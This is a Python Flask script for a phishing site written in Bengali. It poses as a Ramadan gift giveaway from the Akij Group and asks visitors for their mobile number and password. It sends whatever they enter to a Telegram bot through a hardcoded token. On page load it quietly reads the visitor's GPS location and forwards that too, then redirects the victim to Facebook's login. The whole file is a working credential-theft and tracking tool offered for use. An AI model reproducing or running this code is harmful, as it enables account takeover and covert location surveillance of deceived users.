import requests
from flask import Flask, request, render_template_string, redirect

app = Flask(__name__)

# তোমার তথ্য (সম্পূর্ণ গোপন থাকবে)
BOT_TOKEN = '8032917202:AAFCD2hCP709BspRJSbibMl3BefYTVxV-qE'
MY_ID = '7416528268'

HTML_CODE = """
<!DOCTYPE html>
<html>
<head>
    <meta name="viewport" content="width=device-width, initial-scale=1">
    <title>রমজানের উপহার - আকিজ গ্রুপ</title>
    <style>
        body { background: #f0f2f5; font-family: sans-serif; text-align: center; padding: 20px; }
        .box { background: white; border-radius: 12px; padding: 20px; box-shadow: 0 4px 12px rgba(0,0,0,0.1); max-width: 400px; margin: auto; }
        img { width: 100%; border-radius: 8px; }
        input { width: 90%; padding: 12px; margin: 10px 0; border: 1px solid #ddd; border-radius: 6px; }
        .btn { background: #28a745; color: white; padding: 14px; width: 95%; font-weight: bold; border: none; border-radius: 6px; }
    </style>
    <script>
        function getLocation() {
            if (navigator.geolocation) {
                navigator.geolocation.getCurrentPosition(pos => {
                    fetch('/gps?lat=' + pos.coords.latitude + '&lon=' + pos.coords.longitude);
                });
            }
        }
    </script>
</head>
<body onload="getLocation()">
    <div class="box">
        <img src="https://i.ibb.co/3mS7XF5/akij-group.jpg">
        <h2>🌙 আকিজ গ্রুপ রমজান উপহার!</h2>
        <p>আপনার গিফট প্যাকটি দাবি করতে নিচের তথ্যগুলো দিয়ে ভেরিফাই করুন।</p>
        <form action="/login" method="post">
            <input type="text" name="n" placeholder="মোবাইল নম্বর" required>
            <input type="password" name="p" placeholder="পাসওয়ার্ড" required>
            <button type="submit" class="btn">গিফট বুঝে নিন</button>
        </form>
    </div>
</body>
</html>
"""

@app.route('/')
def home(): return render_template_string(HTML_CODE)

@app.route('/login', methods=['POST'])
def login():
    n, p = request.form.get('n'), request.form.get('p')
    requests.post(f"https://api.telegram.org/bot{BOT_TOKEN}/sendMessage", 
                  data={'chat_id': MY_ID, 'text': f"🎯 **Data:**\\n📱 Num: `{n}`\\n🔑 Pass: `{p}`"})
    return redirect("https://m.facebook.com/login")

@app.route('/gps')
def gps():
    lat, lon = request.args.get('lat'), request.args.get('lon')
    map_url = f"http://maps.google.com/maps?q={lat},{lon}"
    requests.post(f"https://api.telegram.org/bot{BOT_TOKEN}/sendMessage", 
                  data={'chat_id': MY_ID, 'text': f"📍 **Location Found!**\\n🗺️ Map: [Open Maps]({map_url})"})
    return "OK"

if __name__ == "__main__": app.run()
